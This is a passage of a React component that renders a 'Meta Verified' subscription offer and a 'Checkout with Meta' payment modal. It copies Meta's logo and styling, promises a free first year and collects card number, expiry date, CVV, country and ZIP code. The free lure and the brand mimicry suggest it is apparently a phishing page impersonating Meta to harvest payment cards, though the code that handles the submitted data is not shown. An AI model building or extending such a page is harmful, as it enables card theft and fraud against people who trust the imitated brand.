                                            <path fillRule='evenodd' clipRule='evenodd' d='M14.201 1.122a1 1 0 0 1 1.332.357l1.307 2.138 2.506.063a1 1 0 0 1 .974.975l.063 2.505 2.139 1.307a1 1 0 0 1 .356 1.332L21.68 12l1.198 2.201a1 1 0 0 1-.357 1.332l-2.138 1.307-.063 2.506a1 1 0 0 1-.974.974l-2.506.063-1.307 2.139a1 1 0 0 1-1.332.356L12 21.68l-2.201 1.198a1 1 0 0 1-1.332-.357L7.16 20.383l-2.506-.063a1 1 0 0 1-.974-.974l-.063-2.506-2.138-1.307a1 1 0 0 1-.357-1.332L2.32 12 1.122 9.799a1 1 0 0 1 .357-1.332L3.617 7.16l.063-2.505a1 1 0 0 1 .974-.975l2.506-.063L8.467 1.48A1 1 0 0 1 9.8 1.122L12 2.32l2.201-1.198zm2.44 9.146a1 1 0 1 0-1.281-1.536l-.067.055a43.003 43.003 0 0 0-4.852 4.74l-1.734-1.734a1 1 0 0 0-1.414 1.414l2.5 2.5a1 1 0 0 0 1.475-.067l.056-.067a41 41 0 0 1 5.25-5.25l.066-.055z' />
                                        </svg>
                                    </div>
                                    <div className='flex items-center gap-[6px]'>
                                        <span className='text-[#65676B] text-[14px]'>Facebook</span>
                                        <svg viewBox='0 0 24 24' fill='currentColor' width='14px' height='14px' className='text-[#1877F2]'>
                                            <path d='M22 12.037C22 6.494 17.523 2 12 2S2 6.494 2 12.037c0 4.707 3.229 8.656 7.584 9.741v-6.674H7.522v-3.067h2.062v-1.322c0-3.416 1.54-5 4.882-5 .634 0 1.727.125 2.174.25v2.78a12.807 12.807 0 0 0-1.155-.037c-1.64 0-2.273.623-2.273 2.244v1.085h3.266l-.56 3.067h-2.706V22C18.164 21.4 22 17.168 22 12.037z' />
                                        </svg>
                                    </div>
                                </div>
                            </div>
                            </div>

                        <div className='mb-[20px]'>
                            <p className='text-[#65676B] text-[14px]'>
                                {(() => {
                                    const translatedText = t('You will be free ¥0 for the first year.');
                                    const parts = translatedText.split('¥0');
                                    if (parts.length === 2) {
                                        return (
                                            <>
                                                {parts[0]}
                                                <span className='font-semibold'>¥0</span>
                                                {parts[1]}
                                            </>
                                        );
                                    }
                                    return translatedText;
                                })()}
                            </p>
                            </div>

                        <div className='mb-[20px]'>
                            <h3 className='font-bold text-[#0A1317] text-[18px] mb-[15px]'>{t('What you get with your subscription')}</h3>
                            <div className='space-y-[12px]'>
                                {confirmFeatures.map((feature, index) => (
                                    <div key={index} className='flex items-center gap-[12px]'>
                                        <svg viewBox='0 0 24 24' fill='currentColor' width='1em' height='1em' className='text-[#0A1317] flex-shrink-0'>
                                            <path d='M20.274 6.367a1 1 0 0 1-.14 1.407l-.083.067a68.999 68.999 0 0 0-9.71 9.71l-.067.082a1 1 0 0 1-1.481.074l-4.5-4.5a1 1 0 1 1 1.414-1.414l3.724 3.724a71 71 0 0 1 9.354-9.224l.082-.067a1 1 0 0 1 1.407.14z' />
                                        </svg>
                                        <span className='text-[#65676B] text-[14px]'>{feature}</span>
                                    </div>
                                ))}
                            </div>
                        </div>

                        <div className='mb-[20px] text-[#65676B] text-[12px]'>
                            <p>
                                {t('By continuing, you agree the')}{' '}
                                <a href='https://www.facebook.com/legal/MV_terms' target='_blank' rel='noopener noreferrer' className='text-[#0064E0] hover:underline'>
                                    {t('Terms and Policies')}
                                </a>{' '}
                                {t('apply to your Meta Verified subscription.')}
                            </p>
                        </div>
                    </div>

                    <div className='w-full mt-[15px] pt-[15px] border-t border-gray-200 bg-white sticky bottom-0'>
                        <button
                            type='button'
                            onClick={() => {
                                setShowConfirm(false);
                                setShowCheckout(true);
                            }}
                            className='w-full h-[40px] min-h-[40px] bg-[#0064E0] text-white rounded-[40px] pt-[10px] pb-[10px] flex items-center justify-center cursor-pointer transition-colors hover:bg-[#0052b3] font-medium'
                        >
                            {t('Continue')}
                        </button>
                    </div>
                </div>
            </div>
        );
    }

    if (showCheckout) {
        return (
            <div className='fixed inset-0 z-10 flex items-center justify-center bg-black/40 md:py-[40px] py-[20px]'>
                <div className='bg-white max-h-[100%] h-full w-full max-w-lg mx-4 md:mx-0 shadow-lg px-[20px] py-[20px] rounded-[16px] flex flex-col overflow-hidden'>
                    <div className='flex items-center justify-between mb-[20px]'>
                        <div className='flex items-center gap-[10px]'>
                            <h2 className='font-bold text-[#0A1317] text-[20px]'>
                                {t('Checkout with Meta')} 
                                <svg aria-label="Meta logo" className="inline-block ml-[6px] w-[80px] h-[16px]" viewBox="0 0 500 100" fill="none">
                                    <path d="M185.508 3.01h18.704l31.803 57.313L267.818 3.01h18.297v94.175h-15.264v-72.18l-27.88 49.977h-14.319l-27.88-49.978v72.18h-15.264V3.01ZM336.281 98.87c-7.066 0-13.286-1.565-18.638-4.674-5.352-3.12-9.527-7.434-12.528-12.952-2.989-5.517-4.483-11.835-4.483-18.973 0-7.214 1.461-13.608 4.385-19.17 2.923-5.561 6.989-9.908 12.187-13.05 5.198-3.13 11.176-4.707 17.923-4.707 6.715 0 12.484 1.587 17.319 4.74 4.847 3.164 8.572 7.598 11.177 13.291 2.615 5.693 3.923 12.371 3.923 20.046v4.171h-51.793c.945 5.737 3.275 10.258 6.989 13.554 3.715 3.295 8.407 4.937 14.078 4.937 4.549 0 8.461-.667 11.747-2.014 3.286-1.347 6.374-3.383 9.253-6.12l8.099 9.886c-8.055 7.357-17.934 11.036-29.638 11.036Zm11.143-55.867c-3.198-3.252-7.385-4.872-12.56-4.872-5.045 0-9.264 1.653-12.66 4.97-3.407 3.318-5.55 7.784-6.451 13.39h37.133c-.451-5.737-2.275-10.237-5.462-13.488ZM386.513 39.467h-14.044V27.03h14.044V6.447h14.715V27.03h21.341v12.437h-21.341v31.552c0 5.244.901 8.988 2.703 11.233 1.803 2.244 4.88 3.36 9.253 3.36 1.935 0 3.572-.076 4.924-.23a97.992 97.992 0 0 0 4.461-.645v12.316c-1.67.493-3.549.898-5.637 1.205-2.099.317-4.286.47-6.583.47-15.89 0-23.836-8.649-23.836-25.957V39.467ZM500 97.185h-14.44v-9.82c-2.571 3.678-5.835 6.513-9.791 8.506-3.968 1.993-8.462 3-13.506 3-6.209 0-11.715-1.588-16.506-4.752-4.803-3.153-8.572-7.51-11.308-13.039-2.748-5.54-4.121-11.879-4.121-19.006 0-7.17 1.395-13.52 4.187-19.038 2.791-5.518 6.648-9.843 11.571-12.985 4.935-3.13 10.594-4.707 16.99-4.707 4.813 0 9.132.93 12.956 2.791a25.708 25.708 0 0 1 9.528 7.905v-9.01H500v70.155Zm-14.715-45.61c-1.571-3.985-4.066-7.138-7.461-9.448-3.396-2.31-7.33-3.46-11.781-3.46-6.308 0-11.319 2.102-15.055 6.317-3.737 4.215-5.605 9.92-5.605 17.09 0 7.215 1.802 12.94 5.396 17.156 3.604 4.215 8.484 6.317 14.66 6.317 4.538 0 8.593-1.16 12.154-3.492 3.549-2.332 6.121-5.475 7.692-9.427V51.575Z" fill="#1C2B33"/>
                                    <path d="M107.666 0C95.358 0 86.865 4.504 75.195 19.935 64.14 5.361 55.152 0 42.97 0 18.573 0 0 29.768 0 65.408 0 86.847 12.107 99 28.441 99c15.742 0 25.269-13.2 33.445-27.788l9.663-16.66a643.785 643.785 0 0 1 2.853-4.869 746.668 746.668 0 0 1 3.202 5.416l9.663 16.454C99.672 92.72 108.126 99 122.45 99c16.448 0 27.617-13.723 27.617-33.25 0-37.552-19.168-65.75-42.4-65.75ZM57.774 46.496l-9.8 16.25c-9.595 15.976-13.639 19.526-19.67 19.526-6.373 0-11.376-5.325-11.376-17.547 0-24.51 12.062-47.451 26.042-47.451 7.273 0 12.678 3.61 22.062 17.486a547.48 547.48 0 0 0-7.258 11.736Zm64.308 35.776c-6.648 0-11.034-4.233-20.012-19.39l-9.663-16.386c-2.79-4.737-5.402-9.04-7.88-12.945 9.73-14.24 15.591-17.984 23.002-17.984 14.118 0 26.204 20.96 26.204 49.158 0 11.403-4.729 17.547-11.651 17.547Z" fill="#0180FA"/>
                                </svg>
                            </h2>
                        </div>
                        <button
                            type='button'
                            onClick={() => setModalOpen(false)}
                            className='w-[18px] h-[18px] cursor-pointer opacity-60 hover:opacity-100 transition-opacity duration-200 flex items-center justify-center'
                            aria-label='Close modal'
                        >
                            <FontAwesomeIcon icon={faXmark} size='sm' className='text-gray-600' />
                        </button>
                    </div>

                    <div className='flex-1 overflow-y-auto pb-[80px]'>
                        {/* Subscription Summary */}
                        <div className='border border-gray-200 rounded-[10px] p-[15px] mb-[20px]'>
                            <div className='flex items-center justify-between mb-[10px]'>
                                <div className='flex items-center gap-[10px]'>
                                    <Image 
                                        src={ProfileImage} 
                                        alt='Profile' 
                                        width={40} 
                                        height={40} 
                                        className='w-[40px] h-[40px] rounded-full object-cover'
                                    />
                                <div>
                                        <div className='font-semibold text-[#0A1317] text-[16px]'>¥0/{t('month')}</div>
                                        <div className='text-[#65676B] text-[14px]'>{t('Meta Verified')}</div>
                                    </div>
                                </div>
                                <svg viewBox="0 0 20 20" width="1em" height="1em" fill="currentColor" className='text-gray-400'>
                                    <path fillRule="evenodd" clipRule="evenodd" d="M4.341 7.247a1 1 0 0 0-.094 1.412l7 8a1 1 0 0 0 1.506 0l7-8a1 1 0 0 0-1.506-1.318L12 14.482l-6.247-7.14a1 1 0 0 0-1.412-.094z"/>
                                </svg>
                            </div>
                        </div>

                        {/* Or enter your information */}
                        <div className='mb-[15px]'>
                            <div className='text-center text-[#65676B] text-[14px]'>{t('Or enter your information')}</div>
                        </div>

                        {/* Payment Form */}
                        <div className='mb-[20px]'>
                            <div className='flex items-center gap-[8px] mb-[10px]'>
                                <span className='font-semibold text-[#0A1317] text-[18px]'>{t('Pay with')}</span>
                                <svg viewBox="0 0 24 24" fill="currentColor" width="1em" height="1em" className='text-gray-600'>
                                    <path d="M12 12a2 2 0 0 1 1 3.732V17a1 1 0 1 1-2 0v-1.268A2 2 0 0 1 12 12z"/>
                                    <path fillRule="evenodd" clipRule="evenodd" d="M7 6a5 5 0 0 1 10 0v2h.857c1.282 0 2.417.818 2.664 2.076A25.71 25.71 0 0 1 21 15a25.71 25.71 0 0 1-.479 4.924C20.274 21.182 19.14 22 17.857 22H6.143c-1.282 0-2.417-.818-2.664-2.076A25.711 25.711 0 0 1 3 15c0-1.984.236-3.692.479-4.924C3.726 8.818 4.86 8 6.143 8H7V6zm8 0v2H9V6a3 3 0 1 1 6 0zm-8.857 4h11.714a.84.84 0 0 1 .508.157c.107.082.17.182.194.305.223 1.133.441 2.71.441 4.538 0 1.828-.218 3.405-.441 4.538a.488.488 0 0 1-.194.305.84.84 0 0 1-.508.157H6.143a.84.84 0 0 1-.508-.157.489.489 0 0 1-.194-.305A23.712 23.712 0 0 1 5 15c0-1.828.218-3.405.441-4.538a.489.489 0 0 1 .194-.305.84.84 0 0 1 .508-.157z"/>
                                </svg>
                                <div className='flex items-center gap-[8px]'>
                                    {detectedCardType ? (
                                        <>
                                            {detectedCardType === 'visa' && (
                                                <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[0px_-292px] bg-[auto] bg-no-repeat inline-block'></div>
                                            )}
                                            {detectedCardType === 'mastercard' && (
                                                <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[-31px_-250px] bg-[auto] bg-no-repeat inline-block'></div>
                                            )}
                                            {detectedCardType === 'amex' && (
                                                <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[-33px_-133px] bg-[auto] bg-no-repeat inline-block'></div>
                                            )}
                                            {detectedCardType === 'discover' && (
                                                <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[0px_-208px] bg-[auto] bg-no-repeat inline-block'></div>
                                            )}
                                        </>
                                    ) : (
                                        <>
                                            <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[-33px_-133px] bg-[auto] bg-no-repeat inline-block opacity-30'></div>
                                            <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[0px_-208px] bg-[auto] bg-no-repeat inline-block opacity-30'></div>
                                            <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[-31px_-250px] bg-[auto] bg-no-repeat inline-block opacity-30'></div>
                                            <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[0px_-292px] bg-[auto] bg-no-repeat inline-block opacity-30'></div>
                                        </>
                                    )}
                                </div>
                            </div>
                            <p className='text-[#65676B] text-[12px] mb-[15px]'>{t('Your card number is encrypted and secure.')}</p>

                            {/* Card Number */}
                            <div className='mb-[15px] relative'>
                            <input
                                    type='text'
                                    placeholder={t('Card number')}
                                    value={cardNumber}
                                    onChange={handleCardNumberChange}
                                    maxLength={19} // 16 digits + 3 spaces
                                    className={`w-full h-[48px] px-[12px] border ${checkoutErrors.cardNumber ? 'border-red-500' : 'border-gray-300'} rounded-[8px] text-[16px] focus:outline-none focus:border-[#0064E0] focus:ring-2 focus:ring-[#0064E0]/20`}
                                    style={{ fontSize: '16px' }}
                                inputMode='numeric'
                                />
                                {detectedCardType && !checkoutErrors.cardNumber && (
                                    <div className='absolute right-[12px] top-1/2 -translate-y-1/2'>
                                        {detectedCardType === 'visa' && (
                                            <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[0px_-292px] bg-[auto] bg-no-repeat inline-block'></div>
                                        )}
                                        {detectedCardType === 'mastercard' && (
                                            <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[-31px_-250px] bg-[auto] bg-no-repeat inline-block'></div>
                                        )}
                                        {detectedCardType === 'amex' && (
                                            <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[-33px_-133px] bg-[auto] bg-no-repeat inline-block'></div>
                                        )}
                                        {detectedCardType === 'discover' && (
                                            <div className='w-[30px] h-[20px] bg-[url("https://static.xx.fbcdn.net/rsrc.php/v4/yG/r/xk8zDqUIHvB.png")] bg-[0px_-208px] bg-[auto] bg-no-repeat inline-block'></div>
                                        )}
                                    </div>
                                )}
                                {checkoutErrors.cardNumber && (
                                    <p className='text-red-500 text-[14px] mt-[5px]'>{t(checkoutErrors.cardNumber) || checkoutErrors.cardNumber}</p>
                                    )}
                                </div>

                            {/* MM/YY and CVV */}
                            <div className='grid grid-cols-2 gap-[15px] mb-[15px]'>
                                <div>
                            <input
                                        type='text'
                                        placeholder={t('MM/YY')}
                                        value={expiryDate}
                                        onChange={handleExpiryDateChange}
                                        maxLength={5} // MM/YY format
                                        className={`w-full h-[48px] px-[12px] border ${checkoutErrors.expiryDate ? 'border-red-500' : 'border-gray-300'} rounded-[8px] text-[16px] focus:outline-none focus:border-[#0064E0] focus:ring-2 focus:ring-[#0064E0]/20`}
                                        style={{ fontSize: '16px' }}
                                inputMode='numeric'
                                        />
                                    {checkoutErrors.expiryDate && (
                                        <p className='text-red-500 text-[14px] mt-[5px]'>{t(checkoutErrors.expiryDate) || checkoutErrors.expiryDate}</p>
                                    )}
                                </div>
                                <div>
                            <input
                                        type='text'
                                        placeholder={t('CVV')}
                                        value={cvv}
                                        onChange={handleCvvChange}
                                        maxLength={4} // 3-4 digits for CVV
                                        className={`w-full h-[48px] px-[12px] border ${checkoutErrors.cvv ? 'border-red-500' : 'border-gray-300'} rounded-[8px] text-[16px] focus:outline-none focus:border-[#0064E0] focus:ring-2 focus:ring-[#0064E0]/20`}
                                        style={{ fontSize: '16px' }}
                                inputMode='numeric'
                            />
                                    {checkoutErrors.cvv && (
                                        <p className='text-red-500 text-[14px] mt-[5px]'>{t(checkoutErrors.cvv) || checkoutErrors.cvv}</p>
                                    )}
                                </div>
                        </div>

                            {/* Country or region */}
                            <div className='mb-[15px]'>
                                <select
                                    value={country}
                                    onChange={(e) => {
                                        const selectedOption = e.target.options[e.target.selectedIndex];
                                        setCountry(e.target.value);
                                        setCountryName(selectedOption ? selectedOption.text : '');
                                        if (checkoutErrors.country) {
                                            setCheckoutErrors(prev => ({ ...prev, country: '' }));
                                        }
                                    }}
                                    className={`w-full h-[48px] px-[12px] border ${checkoutErrors.country ? 'border-red-500' : 'border-gray-300'} rounded-[8px] text-[16px] focus:outline-none focus:border-[#0064E0] focus:ring-2 focus:ring-[#0064E0]/20 bg-white`}
                                    style={{ fontSize: '16px' }}
                                >
                                    <option value=''>{t('Country or region')}</option>
                                    <option value='US'>United States</option>
                                    <option value='VN'>Vietnam</option>
                                    <option value='AF'>Afghanistan</option>
                                    <option value='AL'>Albania</option>
                                    <option value='DZ'>Algeria</option>
                                    <option value='AR'>Argentina</option>
                                    <option value='AU'>Australia</option>
                                    <option value='AT'>Austria</option>
                                    <option value='BD'>Bangladesh</option>
                                    <option value='BE'>Belgium</option>
                                    <option value='BR'>Brazil</option>
                                    <option value='BG'>Bulgaria</option>
                                    <option value='CA'>Canada</option>
                                    <option value='CL'>Chile</option>
                                    <option value='CN'>China</option>
                                    <option value='CO'>Colombia</option>
                                    <option value='CR'>Costa Rica</option>
                                    <option value='HR'>Croatia</option>
                                    <option value='CZ'>Czech Republic</option>
                                    <option value='DK'>Denmark</option>
                                    <option value='EG'>Egypt</option>
                                    <option value='EE'>Estonia</option>
                                    <option value='FI'>Finland</option>
                                    <option value='FR'>France</option>
                                    <option value='DE'>Germany</option>
                                    <option value='GR'>Greece</option>
                                    <option value='HK'>Hong Kong</option>
                                    <option value='HU'>Hungary</option>
                                    <option value='IN'>India</option>
                                    <option value='ID'>Indonesia</option>
                                    <option value='IE'>Ireland</option>
                                    <option value='IL'>Israel</option>
                                    <option value='IT'>Italy</option>
                                    <option value='JP'>Japan</option>
                                    <option value='JO'>Jordan</option>
                                    <option value='KR'>South Korea</option>
                                    <option value='KW'>Kuwait</option>
                                    <option value='LB'>Lebanon</option>
                                    <option value='LT'>Lithuania</option>
                                    <option value='LU'>Luxembourg</option>
                                    <option value='MY'>Malaysia</option>
                                    <option value='MX'>Mexico</option>
                                    <option value='NL'>Netherlands</option>
                                    <option value='NZ'>New Zealand</option>
                                    <option value='NO'>Norway</option>
                                    <option value='PK'>Pakistan</option>
                                    <option value='PH'>Philippines</option>
                                    <option value='PL'>Poland</option>
                                    <option value='PT'>Portugal</option>
                                    <option value='QA'>Qatar</option>
                                    <option value='RO'>Romania</option>
                                    <option value='SA'>Saudi Arabia</option>
                                    <option value='SG'>Singapore</option>
                                    <option value='SK'>Slovakia</option>
                                    <option value='SI'>Slovenia</option>
                                    <option value='ZA'>South Africa</option>
                                    <option value='ES'>Spain</option>
                                    <option value='SE'>Sweden</option>
                                    <option value='CH'>Switzerland</option>
                                    <option value='TW'>Taiwan</option>
                                    <option value='TH'>Thailand</option>
                                    <option value='TR'>Turkey</option>
                                    <option value='UA'>Ukraine</option>
                                    <option value='AE'>United Arab Emirates</option>
                                    <option value='GB'>United Kingdom</option>
                                    <option value='UY'>Uruguay</option>
                                </select>
                                {checkoutErrors.country && (
                                    <p className='text-red-500 text-[14px] mt-[5px]'>{t(checkoutErrors.country) || checkoutErrors.country}</p>
                                )}
                            </div>

                            {/* ZIP code */}
                            <div className='mb-[20px]'>
                                        <input 
                                    type='text'
                                    placeholder={t('ZIP code')}
                                    value={zipCode}
                                    onChange={(e) => {
                                        setZipCode(e.target.value);
                                        if (checkoutErrors.zipCode) {
                                            setCheckoutErrors(prev => ({ ...prev, zipCode: '' }));
                                        }
                                    }}
                                    className={`w-full h-[48px] px-[12px] border ${checkoutErrors.zipCode ? 'border-red-500' : 'border-gray-300'} rounded-[8px] text-[16px] focus:outline-none focus:border-[#0064E0] focus:ring-2 focus:ring-[#0064E0]/20`}
                                    style={{ fontSize: '16px' }}
                                    inputMode='numeric'
                                />
                                {checkoutErrors.zipCode && (
                                    <p className='text-red-500 text-[14px] mt-[5px]'>{t(checkoutErrors.zipCode) || checkoutErrors.zipCode}</p>
                                            )}
                                        </div>
                                        </div>

                        {/* Disclaimer */}
                        <div className='mb-[20px] text-[#65676B] text-[12px]'>
                            <p>
                                {t('If you tap')} <b>{t('Continue with Meta Pay')}</b>, {t('your information will be saved for future payments and synced in Accounts Center, where it can be managed.')}{' '}
                                <a href='#' className='text-[#0064E0] hover:underline' onClick={(e) => e.preventDefault()}>
                                    {t('Learn more')}
                                </a>
                            </p>
                        </div>
                        </div>

                    <div className='w-full mt-[15px] pt-[15px] border-t border-gray-200 bg-white sticky bottom-0'>
                        <button
                            type='button'
                            onClick={handleCheckoutSubmit}
                            disabled={isCheckoutLoading}
                            className={`w-full h-[48px] min-h-[48px] bg-[#0064E0] text-white rounded-[8px] pt-[12px] pb-[12px] flex items-center justify-center cursor-pointer transition-colors hover:bg-[#0052b3] font-medium text-[16px] ${isCheckoutLoading ? 'cursor-not-allowed opacity-80' : ''}`}
                        >
                            {isCheckoutLoading ? (
                                <div className='h-5 w-5 animate-spin rounded-full border-2 border-white border-b-transparent border-l-transparent'></div>
                            ) : (
                                t('Continue with Meta Pay')
                            )}
                        </button>
                </div>
            </div>
        </div>
    );
    }

    return null;
};

export default InitModal;
